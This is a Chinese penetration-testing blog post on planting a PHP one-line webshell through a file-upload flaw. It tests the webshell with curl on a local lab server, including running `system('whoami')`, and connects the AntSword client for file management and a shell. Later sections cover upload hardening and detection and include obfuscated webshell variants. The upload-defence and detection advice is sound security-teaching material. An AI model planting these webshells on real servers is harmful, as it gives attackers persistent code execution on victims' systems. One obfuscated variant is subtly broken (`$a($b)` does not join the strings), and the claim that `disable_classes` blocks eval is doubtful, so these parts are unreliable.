---
title: 一句话木马和蚁剑：拿到上传点之后怎么把权限稳住
date: 2026-11-26
category: 渗透测试
tags: [一句话木马, 蚁剑, 文件上传, 后渗透]
excerpt: 文件上传能打通只是第一步，真正好用的是把上传点换成一句话木马，再用蚁剑接上去。这篇记一遍完整流程，顺便说清楚它为什么能工作、以及防守方该堵哪里。
---

上传点打通之后，如果只是弹个 `alert`，说明不了太多问题。把 payload 换成一句话木马，再用客户端接上去，才叫真正拿到了这个目录的读写和执行。

## 一、一句话木马长什么样

php 的一句话木马核心只有一行：

```php
<?php @eval($_POST["pass"]); ?>
```

拆开看三个部分：`$_POST["pass"]` 接收名为 `pass` 的参数，`eval` 把参数内容当 PHP 代码执行，`@` 压掉报错。所以发一个 POST，`pass` 里写什么，服务器就执行什么。

它小到可以塞进图片的注释段、塞进 `Content-Type` 伪装过的文件里，这就是它流行的原因。

## 二、先手动验证它能不能跑

别急着开客户端，先用 curl 确认木马活着。写成 `php -S` 起的站点根目录下的 `shell.php`：

```bash
curl -s -X POST --data "pass=echo 7*7;" http://127.0.0.1:8080/shell.php
```

返回 `49`，说明 PHP 代码被解析执行了。再要一个身份：

```bash
curl -s -X POST --data "pass=system('whoami');" http://127.0.0.1:8080/shell.php
```

返回 `phantom\phantom`，即 Web 服务的运行账号。到这一步，后面所有操作都是锦上添花。

## 三、用蚁剑接上去

蚁剑（AntSword）是个图形化的 webshell 客户端，把「发 POST、取回显、解析成文件列表」这套活封装成了界面。填 URL、填参数名 `pass`、编码器选默认，双击就连上了。

![](../assets/img/lab/antsword-filemanager.png)

左侧是目录树，右侧是文件列表，路径框里能直接跳转。上面这一屏就是连上 `shell.php` 之后看到的目标目录，`shell.php` 自己也在列表里。

能做的操作都在右键菜单里：下载、上传、编辑、改权限、改时间戳，还有「在此处打开终端」——那是把命令执行包成了 cmd 的样子，`whoami`、`ipconfig` 都能直接敲。

## 四、它为什么防不住

三个原因叠在一起：

1. 上传点只看 `Content-Type` 或者只看扩展名，改个字段就绕过去了；
2. 上传目录允许解析 PHP，文件落进去就是一个可执行的入口；
3. 文件名可控，攻击者想叫 `shell.php` 就叫 `shell.php`，不用猜路径。

## 五、防守方该改哪里

按性价比排：

```php
// 1. 扩展名白名单，不信 Content-Type
$allow = ['jpg', 'png', 'gif'];
$ext = strtolower(pathinfo($_FILES['f']['name'], PATHINFO_EXTENSION));
if (!in_array($ext, $allow, true)) { exit('bad type'); }

// 2. 重命名，别让攻击者决定文件名
$name = bin2hex(random_bytes(8)) . '.' . $ext;

// 3. 落盘目录禁止执行（nginx）
// location ^~ /uploads/ { location ~ \.php$ { deny all; } }
```

再加一条：`disable_functions` 里把 `system`、`exec`、`passthru`、`eval` 相关的都关掉（`eval` 不是函数关不掉，得靠 `disable_classes` 和 open_basedir）。真要做到「一句话木马进来也跑不动」，靠的是 `open_basedir` 限制目录 + 上传目录不可执行，而不是查关键字。

## 六、顺手记一条检测思路

防守方查 webshell，别只查 `eval($_POST`。一句话木马可以变形：

```php
<?php $a = "ass"; $b = "ert"; @$a($b)($_POST['x']); ?>
<?php call_user_func('assert', $_POST['x']); ?>
```

所以规则要盯的是行为：`$_POST` 的值进入了执行类函数、上传目录里出现了 PHP 文件、同一个 IP 对同一个 PHP 文件高频 POST 且参数名固定。这三条比特征码稳。
